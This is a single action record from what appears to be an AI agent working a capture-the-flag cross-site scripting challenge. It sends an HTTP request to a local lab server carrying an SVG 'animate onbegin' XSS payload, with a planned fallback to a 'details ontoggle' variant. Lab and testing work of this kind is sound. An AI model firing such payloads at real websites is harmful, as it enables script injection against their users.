# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, success when response contains Congratulations or flag; SVG animate onbegin should auto-fire in PhantomJS rendering; if Failed try details ontoggle","directly_call_identifier":"svg_animate_onbegin_flag_check","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"name=\u003csvg\u003e\u003canimate onbegin=alert('XSS') attributeName=x dur=1s\u003e","redirect-times":3,"show-request":"yes","timeout":15,"url":"http://127.0.0.1:32831/page"}}
```

